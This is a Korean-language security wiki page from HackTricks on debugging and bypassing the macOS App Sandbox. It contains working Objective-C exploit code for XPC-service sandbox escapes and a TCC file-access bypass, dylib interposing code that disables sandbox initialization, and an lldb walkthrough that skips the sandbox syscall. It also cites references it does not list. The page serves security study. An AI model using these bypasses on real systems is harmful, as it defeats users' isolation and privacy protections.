# <span class="translation-source-anchor" id="macos-sandbox-debug--bypass"></span>macOS 샌드박스 디버깅 및 우회

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sandbox-loading-process"></span>샌드박스 로딩 과정

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>이미지 출처: <a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

앞선 이미지에서는 **`com.apple.security.app-sandbox`** 권한을 가진 애플리케이션을 실행할 때 **샌드박스가 어떻게 로드되는지** 확인할 수 있습니다.

컴파일러는 `/usr/lib/libSystem.B.dylib`을 바이너리에 링크합니다.

그런 다음 **`libSystem.B`** 은 여러 함수를 호출하고, 마침내 **`xpc_pipe_routine`** 이 앱의 권한을 **`securityd`** 에 전송합니다. securityd는 해당 프로세스를 샌드박스 안에 격리해야 하는지 확인하고, 그렇다면 격리합니다.\
마지막으로 **`__sandbox_ms`** 를 호출해 샌드박스를 활성화하며, 이 함수는 **`__mac_syscall`** 을 호출합니다.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="possible-bypasses"></span>가능한 우회 방법

### <span class="translation-source-anchor" id="bypassing-quarantine-attribute"></span>격리 속성 우회

**샌드박스 프로세스가 생성한 파일**에는 샌드박스 탈출을 방지하기 위해 **격리 속성**이 추가됩니다. 새 앱을 놓고 실행하려고 하면 격리 플래그가 실행을 막습니다. 따라서 **격리 속성 *없이* 파일이나 폴더를 놓을 수 있다면 App Sandbox를 탈출할 수 있습니다** . `.app` 번들을 놓고 `open`으로 실행하기만 하면 됩니다. 새로 실행된 프로세스는 사용자의 샌드박스가 아니라 LaunchServices에서 실행되기 때문입니다.

**격리되지 않은 파일을 놓는** 확실한 방법은 **다른 프로세스에 대신 파일을 만들도록 요청하는 것**입니다. Mickey Jin의 [**macOS 샌드박스 탈출의 새로운 시대**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)에 설명된 것처럼, **App Sandbox**는 놓인 파일에 격리 속성을 표시하지만 **Service Sandbox에서 실행되는 XPC 서비스는 그렇지 않습니다**. 따라서 인증이 필요 없는 여러 XPC 서비스를 "격리 세탁" 수단으로 사용할 수 있습니다.<sup>[[4]](#references)</sup>

- **CVE-2023-27944** (`TrialArchivingService`) 및 **CVE-2023-32414** (`ArchiveService`): 샌드박스 앱이 전달한 아카이브를 지정한 위치에 압축 해제하며, 압축 해제된 콘텐츠에 격리 xattr을 **전파하지 않습니다** .
- **CVE-2023-42977** (`PerfPowerServicesSignpostReader`): `submitSignpostDataWithConfig:`의 경로 탐색 취약점을 이용하면 **격리되지 않은 임의의 디렉터리를 생성**할 수 있어, 컨테이너 외부에 전체 `.app` 번들 구조를 만드는 데 충분합니다.
- **CVE-2024-27864** (`diskimagescontroller.xpc`): 격리된 DMG를 연결하면서 **결과 장치는 격리하지 않으므로**, 마운트된 볼륨의 앱을 실행할 수 있습니다.

> [!TIP]
> 압축을 풀면 대개 **실행 권한 비트가 제거됩니다**. CVE-2023-27944에서 사용된 해결 방법은 번들의 기본 실행 파일로 기존에 서명된 시스템 바이너리(예: `/System/Library/CoreServices/Automator Application Stub`)를 가리키는 **심볼릭 링크**를 두는 것이었습니다. 그러면 놓인 파일에 `+x` 권한을 부여하지 않아도 실행할 수 있습니다.

> [!CAUTION]
> 이 방법이 통하는 이유는 검사가 **실행하려는 항목에 설정된 플래그**를 기준으로 이뤄지기 때문입니다. *“Finder 또는 GUI에서 앱이나 다른 실행 코드를 실행하면, macOS는 로드하기 전에 해당 항목의 격리 플래그를 확인합니다”*, 그런 다음에야 *“전체 ‘최초 실행’ 보안 검사를 위해 Gatekeeper로 전달됩니다”* ([설명: 격리](https://eclecticlight.co/2021/12/11/explainer-quarantine/)). 실행하려는 번들에 플래그가 없으면 Gatekeeper 검사도 없습니다. 바로 이것이 위 CVE들이 제공하는 수단입니다.<sup>[[5]](#references)</sup>
>
> 이미 실행이 승인된 `.app` 번들(“실행 승인됨” 플래그가 설정된 격리 xattr이 있는 번들)을 악용할 수도 있습니다. 다만 이제는 권한이 있는 TCC 권한이 없다면 **`.app`** 번들 내부에 쓸 수 없습니다. 샌드박스 안에서는 그런 권한을 얻을 수 없습니다.

### <span class="translation-source-anchor" id="abusing-open-functionality"></span>Open 기능 악용

[**Word 샌드박스 우회에 관한 마지막 예시**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv)에서는 **`open`** CLI 기능을 악용해 샌드박스를 우회할 수 있는 방법을 확인할 수 있습니다.


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### <span class="translation-source-anchor" id="launch-agentsdaemons"></span>Launch Agent/Daemon

애플리케이션이 **샌드박스에서 실행되도록 설계되어 있더라도** (`com.apple.security.app-sandbox`), 예를 들어 **LaunchAgent에서 실행되면** (`~/Library/LaunchAgents`) 샌드박스를 우회할 수 있습니다.\
[**이 게시물**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)에서 설명한 것처럼, 샌드박스 처리된 애플리케이션으로 지속성을 확보하려는 경우, 해당 애플리케이션을 LaunchAgent로 자동 실행되도록 설정하고 DyLib 환경 변수를 통해 악성 코드를 주입할 수도 있습니다.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-auto-start-locations"></span>자동 시작 위치 악용

샌드박스 프로세스가 **쓸 수 있는** 위치에 **나중에 샌드박스되지 않은 애플리케이션이 바이너리를 실행하게 된다면**, 그곳에 바이너리를 **배치하기만 해도 탈출**할 수 있습니다. 이러한 위치의 좋은 예로 `~/Library/LaunchAgents` 또는 `/System/Library/LaunchDaemons`가 있습니다.

이를 위해 **두 단계**가 필요할 수도 있습니다. **더 허용적인 샌드박스** (`file-read*`, `file-write*`)를 사용하는 프로세스가 코드를 실행하게 한 다음, 그 코드가 **샌드박스 밖에서 실행될** 위치에 파일을 쓰도록 해야 합니다.

**자동 시작 위치**에 관한 이 페이지를 확인하세요:


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### <span class="translation-source-anchor" id="abusing-other-processes"></span>다른 프로세스 악용

샌드박스 프로세스에서 더 제한이 적은 샌드박스(또는 샌드박스가 없는 상태)로 실행 중인 다른 프로세스를 **침해할 수 있다면** , 해당 프로세스의 샌드박스로 탈출할 수 있습니다:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="available-system-and-user-mach-services"></span>사용 가능한 시스템 및 사용자 Mach 서비스

샌드박스에서는 프로필 `application.sb`에 정의된 XPC를 통해 특정 **Mach 서비스**와 통신할 수도 있습니다. 이러한 서비스 중 하나를 **악용**할 수 있다면 **샌드박스에서 탈출**할 수도 있습니다.

[이 분석 글](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)에서 설명한 것처럼 Mach 서비스 정보는 `/System/Library/xpc/launchd.plist`에 저장됩니다. 해당 파일에서 `<string>System</string>` 및 `<string>User</string>`을 검색하면 모든 시스템 및 사용자 Mach 서비스를 찾을 수 있습니다.<sup>[[4]](#references)</sup>

또한 `bootstrap_look_up`을 호출하여 Mach 서비스를 샌드박스 애플리케이션에서 사용할 수 있는지 확인할 수 있습니다:

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### <span class="translation-source-anchor" id="available-pid-mach-services"></span>사용 가능한 PID Mach 서비스

이 Mach 서비스는 처음에 [이 분석 글에서 샌드박스를 탈출하는 데](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) 악용되었습니다. 당시에는 애플리케이션과 해당 프레임워크에 필요한 **모든 XPC 서비스**가 앱의 PID 도메인에 표시되었습니다(이 서비스는 `ServiceType`이 `Application`인 Mach 서비스입니다).<sup>[[4]](#references)</sup>

**PID 도메인 XPC 서비스에 연결하려면** 다음과 같은 줄을 앱에 등록하기만 하면 됩니다:

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

또한 `System/Library/xpc/launchd.plist`에서 `<string>Application</string>`을 검색하여 모든 **Application** Mach 서비스를 찾을 수 있습니다.

유효한 XPC 서비스를 찾는 또 다른 방법은 다음 위치에 있는 서비스를 확인하는 것입니다:

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

이 기법을 악용한 여러 예시는 [**원본 분석 글**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)에서 확인할 수 있으며, 다음은 그중 일부를 요약한 예시입니다.<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

이 서비스는 항상 `YES`를 반환해 모든 XPC 연결을 허용하며, `runTask:arguments:withReply:` 메서드는 임의의 매개변수로 임의의 명령을 실행합니다.

익스플로잇은 "아주 간단하게" 다음과 같이 이루어졌습니다:

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

이 XPC 서비스는 항상 `YES`를 반환해 모든 클라이언트를 허용했으며, `createZipAtPath:hourThreshold:withReply:` 메서드는 폴더 경로를 받아 ZIP 파일로 압축했습니다.

따라서 가짜 앱 폴더 구조를 만들고 압축한 다음, 압축을 풀어 실행하면 샌드박스에서 벗어날 수 있습니다. 새 파일에는 격리 속성이 설정되지 않기 때문입니다.

익스플로잇은 다음과 같습니다:

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

이 XPC 서비스는 모든 연결을 허용하는 `extendAccessToURL:completion:` 메서드를 통해 XPC 클라이언트에 임의의 URL에 대한 읽기 및 쓰기 권한을 부여합니다. XPC 서비스에 FDA 권한이 있으므로, 이 권한을 악용해 TCC를 완전히 우회할 수 있습니다.

익스플로잇은 다음과 같습니다:

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### <span class="translation-source-anchor" id="static-compiling--dynamically-linking"></span>정적 컴파일 및 동적 링크

[**이 연구**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)에서는 샌드박스를 우회하는 두 가지 방법을 발견했습니다. 샌드박스는 **libSystem** 라이브러리가 로드될 때 사용자 공간에서 적용되므로, 바이너리가 이 라이브러리의 로드를 피하면 샌드박스가 적용되지 않습니다:<sup>[[2]](#references)</sup>

- 바이너리를 **완전히 정적으로 컴파일**하면 해당 라이브러리의 로드를 피할 수 있습니다.
- **바이너리가 어떤 라이브러리도 로드할 필요가 없다면** (링커도 libSystem에 있기 때문), libSystem을 로드할 필요가 없습니다.

### <span class="translation-source-anchor" id="shellcodes"></span>셸코드

ARM64에서는 **셸코드조차도** `libSystem.dylib`에 링크되어야 합니다:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### <span class="translation-source-anchor" id="not-inherited-restrictions"></span>상속되지 않는 제한

**[이 글의 보너스 부분](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)** 에서 설명했듯이, 다음과 같은 샌드박스 제한은:<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

예를 들어 새 프로세스를 실행해 우회할 수 있습니다:

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

하지만 물론 이 새 프로세스는 부모 프로세스의 권한 부여 항목이나 권한을 상속하지 않습니다.

### <span class="translation-source-anchor" id="replacing-an-inherited-sandbox-with-spawn-attributes-older-macos"></span>spawn 속성으로 상속된 샌드박스 대체하기(macOS 구버전)

일반적인 `posix_spawn()` 자식 프로세스는 부모의 샌드박스를 상속합니다. 2026년 2월 수정 사항이 적용되기 전 macOS 빌드에서는 샌드박스가 적용된 부모 프로세스가 `posix_spawnattr_setmacpolicyinfo_np()`를 통해 `Sandbox` MAC 정책에 **내장 프로파일 이름**을 전달할 수 있었습니다. 그러면 자식 프로세스에는 부모의 제한 *대신* 해당 프로파일이 적용되었습니다. 내장된 `no-network` 프로파일은 여전히 사용자의 홈 디렉터리 접근을 허용하므로, `/bin/bash` 같은 자식 프로세스는 App Sandbox를 적용받는 부모 프로세스가 접근할 수 없는 파일도 다룰 수 있었습니다. 이는 별도의 서비스가 프로세스를 시작하는 [LaunchServices의 `open` 경로](#not-inherited-restrictions)와는 다릅니다. 일반적인 입력 경로는 [MACF 정책별 spawn 속성](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input)을 참조하세요.<sup>[[7]](#references)</sup>

경계 동작을 테스트하려면 **영향을 받는 격리된 macOS 호스트**에서 앱 컨테이너 외부의 홈 디렉터리에 무해한 카나리아 파일을 만듭니다. 이미 샌드박스에 있는 부모 프로세스에서 동일한 자식 프로세스를 먼저 일반 `posix_spawn()`으로 실행한 다음, `no-network`를 선택하는 Sandbox spawn 속성 블롭을 사용해 실행하고, 자식 프로세스가 카나리아 파일을 읽을 수 있는지 비교합니다. 다음 코드 조각은 Siguza의 [샘플 실행기](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)에 있는 비공개 `sandbox_spawnattr_t` 정의와 함수 선언을 사용합니다. 테스트 앱에 통합할 때는 일반적인 오류 처리를 추가하세요.<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

`posix_spawn()`이 성공적으로 반환되었다고 해서 탈출이 증명되는 것은 아닙니다. **자식 프로세스의 실효 파일 접근 권한**을 일반 자식 프로세스의 기준 동작과 비교하세요. 패치된 시스템은 비공개 `com.apple.private.security.sandbox-spawnattrs` 권한이 없는 한, 이미 샌드박스에 있는 호출자가 요청한 내장 프로파일을 거부합니다. 이 과거 동작을 현재도 가능한 우회 방법으로 간주하지 마세요.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="entitlements"></span>권한

일부 **동작**은 애플리케이션에 특정 **권한**이 있으면 **샌드박스에서 허용될** 수도 있다는 점에 유의하세요. 예를 들면 다음과 같습니다.

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### <span class="translation-source-anchor" id="interposting-bypass"></span>인터포징을 통한 우회

**인터포징**에 대한 자세한 내용은 다음을 확인하세요.


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### <span class="translation-source-anchor" id="interpost-_libsecinit_initializer-to-prevent-the-sandbox"></span>샌드박스를 무력화하기 위해 `_libsecinit_initializer`를 인터포즈하기

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### <span class="translation-source-anchor" id="interpost-__mac_syscall-to-prevent-the-sandbox"></span>샌드박스를 무력화하기 위해 `__mac_syscall`을 인터포즈하기

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### <span class="translation-source-anchor" id="debug--bypass-sandbox-with-lldb"></span>lldb로 샌드박스 디버깅 및 우회하기

샌드박스가 적용되어야 하는 애플리케이션을 컴파일해 보겠습니다.

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

그런 다음 앱을 컴파일합니다.

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> 이 앱은 샌드박스에서 **허용하지 않는** **`~/Desktop/del.txt`** 파일을 **읽으려고** 합니다.\
> 샌드박스를 우회하면 파일을 읽을 수 있으므로 해당 위치에 파일을 만듭니다.
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

샌드박스가 언제 로드되는지 확인하기 위해 애플리케이션을 디버깅해 보겠습니다.

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 33, contents = \"/usr/lib/system/libcopyfile.dylib\" }\n\t\t7: <string: 0x600000c00210> { length = 35, contents = \"/usr/lib/system/libcorecry"...

# The 3 arg is the address were the XPC response will be stored
(lldb) register read x2
  x2 = 0x000000016fdfd660

# Move until the end of the function
(lldb) finish

# Read the response
## Check the address of the sandbox container in SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY
(lldb) memory read -f p 0x000000016fdfd660 -c 1
0x16fdfd660: 0x0000600003d04000
(lldb) p (char *) xpc_copy_description(0x0000600003d04000)
(char *) $4 = 0x0000000100204280 "<dictionary: 0x600003d04000> { count = 7, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ID_KEY\" => <string: 0x600000c04d50> { length = 22, contents = \"xyz.hacktricks.sandbox\" }\n\t\"SECINITD_REPLY_MESSAGE_QTN_PROC_FLAGS_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY\" => <string: 0x600000c04e10> { length = 65, contents = \"/Users/carlospolop/Library/Containers/xyz.hacktricks.sandbox/Data\" }\n\t\"SECINITD_REPLY_MESSAGE_SANDBOX_PROFILE_DATA_KEY\" => <data: 0x600001704100>: { length = 19027 bytes, contents = 0x0000f000ba0100000000070000001e00350167034d03c203... }\n\t\"SECINITD_REPLY_MESSAGE_VERSION_NUMBER_KEY\" => <int64: 0xaa3e660cef06712f>: 1\n\t\"SECINITD_MESSAGE_TYPE_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_FAILURE_CODE\" => <uint64: 0xaabe660cef067127>: 0\n}"

# To bypass the sandbox we need to skip the call to __mac_syscall
# Lets put a breakpoint in __mac_syscall when x1 is 0 (this is the code to enable the sandbox)
(lldb) breakpoint set --name __mac_syscall --condition '($x1 == 0)'
(lldb) c

# The 1 arg is the name of the policy, in this case "Sandbox"
(lldb) memory read -f s $x0
0x19300eb22: "Sandbox"

#
# BYPASS
#

# Due to the previous bp, the process will be stopped in:
Process 2517 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000187659900 libsystem_kernel.dylib`__mac_syscall
libsystem_kernel.dylib`:
->  0x187659900 <+0>:  mov    x16, #0x17d
    0x187659904 <+4>:  svc    #0x80
    0x187659908 <+8>:  b.lo   0x187659928               ; <+40>
    0x18765990c <+12>: pacibsp

# To bypass jump to the b.lo address modifying some registers first
(lldb) breakpoint delete 1 # Remove bp
(lldb) register write $pc 0x187659928 #b.lo address
(lldb) register write $x0 0x00
(lldb) register write $x1 0x00
(lldb) register write $x16 0x17d
(lldb) c
Process 2517 resuming
Sandbox Bypassed!
Process 2517 exited with status = 0 (0x00000000)
```

> [!WARNING] > **샌드박스를 우회하더라도 TCC**는 프로세스가 데스크톱의 파일을 읽도록 허용할지 사용자에게 묻습니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Jonathan Levin - Apple 샌드박스: 수렁 속으로 더 깊이 (HITB GSEC 2016 슬라이드)](http://newosxbook.com/files/HITSB.pdf)
- [2] [Saagar Jha - Mac App Store 샌드박스 탈출](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)
- [3] [Jonathan Levin - Apple 샌드박스: 수렁 속으로 더 깊이 (HITB GSEC 2016)](https://www.youtube.com/watch?v=mG715HcDgO8)
- [4] [Mickey Jin - macOS 샌드박스 탈출의 새로운 시대](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) (XPC 서비스를 통한 격리 해제 상태의 파일 생성: CVE-2023-27944, CVE-2023-32414, CVE-2023-42977, CVE-2024-27864)
- [5] [The Eclectic Light Company - 설명: 검역](https://eclecticlight.co/2021/12/11/explainer-quarantine/)
